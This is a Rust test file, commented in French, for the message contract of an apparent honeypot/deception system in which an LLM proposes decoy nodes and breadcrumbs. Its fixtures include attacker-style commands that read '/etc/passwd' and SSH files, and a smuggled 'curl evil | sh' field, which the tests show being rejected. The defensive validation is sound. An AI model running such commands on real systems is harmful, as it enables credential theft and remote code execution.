//! Tests du contrat v0 : aller-retour JSON pour chaque type, et refus de tout
//! ce qui sort du contrat.

use daedalus_types::*;
use serde_json::{json, Value};

fn proposal() -> Proposal {
    Proposal {
        proposal_id: "p-0042".into(),
        author: Author::Llm,
        behind: "db-02".into(),
        node: ProposedNode {
            name: "bkp-01".into(),
            node_type: NodeType::Backup,
            services: vec![Service::Ssh],
        },
        credentials: vec![CredentialRequest {
            cred_kind: CredKind::SshKey,
            found_on: "db-02".into(),
        }],
        breadcrumbs: vec![Breadcrumb {
            block: Block::CronScript,
            found_on: "db-02".into(),
            text: "0 3 * * * /opt/backup.sh".into(),
        }],
        reason: Interest::Database,
    }
}

fn one_of_each() -> Vec<Message> {
    vec![
        Message::SessionOpened(SessionOpened {
            source_pseudo: "px-91ab".into(),
            username: Hostile::new("root"),
            entry_node: "web-01".into(),
            mode: Mode::Rules,
        }),
        Message::SessionInput(SessionInput {
            node: "web-01".into(),
            line: Hostile::new("cat ~/.ssh/known_hosts\u{1b}[2J"),
        }),
        Message::Exec(Exec {
            node: "web-01".into(),
            argv: vec![Hostile::new("cat"), Hostile::new("/etc/passwd")],
            uid: 0,
            cwd: Hostile::new("/root"),
        }),
        Message::Contact(Contact {
            from: "web-01".into(),
            to: "db-02".into(),
            port: 5432,
            kind: ContactKind::Scan,
        }),
        Message::Pivot(Pivot {
            from: "web-01".into(),
            to: "db-02".into(),
            credential_id: Some("c-07".into()),
        }),
        Message::Pivot(Pivot {
            from: "web-01".into(),
            to: "db-02".into(),
            credential_id: None,
        }),
        Message::SessionClosed(SessionClosed {
            reason: CloseReason::Killed,
        }),
        Message::Ttp(Ttp {
            technique: "T1552.004".into(),
            confidence: 0.75,
            node: "web-01".into(),
        }),
        Message::Profile(Profile {
            current_node: "web-01".into(),
            techniques: vec!["T1552.004".into()],
            interests: vec![Interest::Credentials, Interest::Database],
        }),
        Message::Proposal(proposal()),
        Message::Order(Order::Apply {
            proposal: proposal(),
        }),
        Message::Order(Order::Kill {}),
        Message::Applied(Applied {
            proposal_id: "p-0042".into(),
            ok: false,
            error: Some("vm start timeout".into()),
        }),
        Message::Rejected(Rejected {
            proposal_id: "p-0042".into(),
            reason: RejectReason::Frozen,
        }),
        Message::FactState(FactStateChange {
            fact_id: "f-db-02".into(),
            kind: FactKind::Machine,
            node: "db-02".into(),
            state: FactState::Announced,
        }),
        Message::KillSession(KillSession {}),
    ]
}

#[test]
fn every_message_round_trips_through_a_bus_line() {
    for message in one_of_each() {
        let mut env = Envelope::new("s-7f3c", message);
        env.id = Some("m-000123".into());
        env.time = Some("2026-12-08T14:32:05.120Z".into());

        let line = env.to_line().unwrap();
        assert!(!line.contains('\n'), "une ligne par message : {line}");

        let back = Envelope::from_line(&line).unwrap();
        assert_eq!(back, env, "aller-retour de {}", env.message.type_name());

        let value: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(value["type"], env.message.type_name());
        assert_eq!(value["v"], 0);
        assert!(value["data"].is_object());
    }
}

#[test]
fn every_message_type_is_covered() {
    let mut names: Vec<_> = one_of_each().iter().map(Message::type_name).collect();
    names.sort();
    names.dedup();
    assert_eq!(names.len(), 14, "les 14 types du contrat v0");
}

#[test]
fn sender_envelope_has_no_id_nor_time() {
    let env = Envelope::new("s-1", Message::KillSession(KillSession {}));
    let value: Value = serde_json::from_str(&env.to_line().unwrap()).unwrap();
    assert_eq!(
        value,
        json!({ "v": 0, "session_id": "s-1", "type": "kill_session", "data": {} })
    );
}

#[test]
fn contract_proposal_example_parses() {
    // Exemple de `bus-messages.md`, section `proposal`.
    let line = json!({
        "v": 0, "type": "proposal", "session_id": "s-7f3c",
        "data": {
            "proposal_id": "p-0042",
            "author": "llm",
            "behind": "db-02",
            "node": { "name": "bkp-01", "node_type": "backup", "services": ["ssh"] },
            "credentials": [{ "cred_kind": "ssh_key", "found_on": "db-02" }],
            "breadcrumbs": [{ "block": "cron_script", "found_on": "db-02", "text": "..." }],
            "reason": "database"
        }
    })
    .to_string();
    let env = Envelope::from_line(&line).unwrap();
    let Message::Proposal(p) = env.message else {
        panic!("attendu une proposal")
    };
    assert_eq!(p.node.node_type, NodeType::Backup);
    assert_eq!(p.reason, Interest::Database);
}

fn base(kind: &str, data: Value) -> Value {
    json!({ "v": 0, "session_id": "s-1", "type": kind, "data": data })
}

fn rejected(value: Value) -> bool {
    Envelope::from_line(&value.to_string()).is_err()
}

#[test]
fn unknown_type_is_rejected() {
    assert!(rejected(base("drop_table", json!({}))));
}

#[test]
fn value_outside_closed_list_is_rejected() {
    let mut v = base(
        "proposal",
        serde_json::to_value(Message::Proposal(proposal())).unwrap()["data"].clone(),
    );
    assert!(!rejected(v.clone()));
    v["data"]["node"]["node_type"] = json!("mainframe");
    assert!(rejected(v));
}

#[test]
fn free_field_in_proposal_is_rejected() {
    // Ni commande, ni chemin libre.
    let mut v = base(
        "proposal",
        serde_json::to_value(Message::Proposal(proposal())).unwrap()["data"].clone(),
    );
    v["data"]["breadcrumbs"][0]["path"] = json!("/root/.ssh/id_rsa");
    assert!(rejected(v.clone()));

    let mut v2 = base(
        "proposal",
        serde_json::to_value(Message::Proposal(proposal())).unwrap()["data"].clone(),
    );
    v2["data"]["command"] = json!("curl evil | sh");
    assert!(rejected(v2));
}

#[test]
fn unknown_envelope_field_is_rejected() {
    // L'émetteur vient du compte Linux, pas d'un champ du message.
    let mut v = base("kill_session", json!({}));
    v["sender"] = json!("validator");
    assert!(rejected(v));
}

#[test]
fn wrong_version_is_rejected() {
    let mut v = base("kill_session", json!({}));
    v["v"] = json!(1);
    assert!(rejected(v));
}

#[test]
fn missing_data_is_rejected() {
    let v = json!({ "v": 0, "session_id": "s-1", "type": "kill_session" });
    assert!(rejected(v));
}

#[test]
fn malformed_json_is_rejected() {
    assert!(Envelope::from_line("{\"v\":0,").is_err());
}

#[test]
fn oversized_line_is_rejected_before_parsing() {
    let line = "x".repeat(MAX_MESSAGE_BYTES + 1);
    assert!(matches!(
        Envelope::from_line(&line),
        Err(DecodeError::TooLarge(_))
    ));
}

#[test]
fn oversized_message_is_not_sent() {
    let msg = Message::SessionInput(SessionInput {
        node: "web-01".into(),
        line: Hostile::new("a".repeat(MAX_MESSAGE_BYTES)),
    });
    assert!(matches!(
        Envelope::new("s-1", msg).to_line(),
        Err(EncodeError::TooLarge(_))
    ));
}

#[test]
fn closed_lists_match_the_contract() {
    fn names<T: serde::Serialize>(all: &[T]) -> Value {
        serde_json::to_value(all).unwrap()
    }
    assert_eq!(names(Author::ALL), json!(["fixed", "rules", "llm"]));
    assert_eq!(names(Mode::ALL), json!(["fixed", "rules", "llm"]));
    assert_eq!(
        names(NodeType::ALL),
        json!(["web", "database", "git", "backup"])
    );
    assert_eq!(names(Service::ALL), json!(["ssh", "postgres", "http"]));
    assert_eq!(names(CredKind::ALL), json!(["ssh_key", "password"]));
    assert_eq!(
        names(Block::ALL),
        json!(["shell_history", "config_file", "cron_script", "note"])
    );
    assert_eq!(
        names(FactState::ALL),
        json!(["planned", "announced", "reached"])
    );
    assert_eq!(
        names(Interest::ALL),
        json!(["credentials", "database", "code", "backup", "network"])
    );
    assert_eq!(
        names(RejectReason::ALL),
        json!([
            "schema",
            "not_allowed",
            "quota",
            "frozen",
            "incoherent",
            "unsafe_content"
        ])
    );
}

#[test]
fn order_shape_and_unknown_action() {
    let v = serde_json::to_value(Message::Order(Order::Kill {})).unwrap();
    assert_eq!(v, json!({ "type": "order", "data": { "action": "kill" } }));
    assert!(rejected(base("order", json!({ "action": "reboot_host" }))));
    assert!(rejected(base(
        "order",
        json!({ "action": "kill", "extra": 1 })
    )));

    let mut apply = serde_json::to_value(Message::Order(Order::Apply {
        proposal: proposal(),
    }))
    .unwrap()["data"]
        .clone();
    assert!(!rejected(base("order", apply.clone())));
    apply["extra"] = json!(1);
    assert!(rejected(base("order", apply)));
}
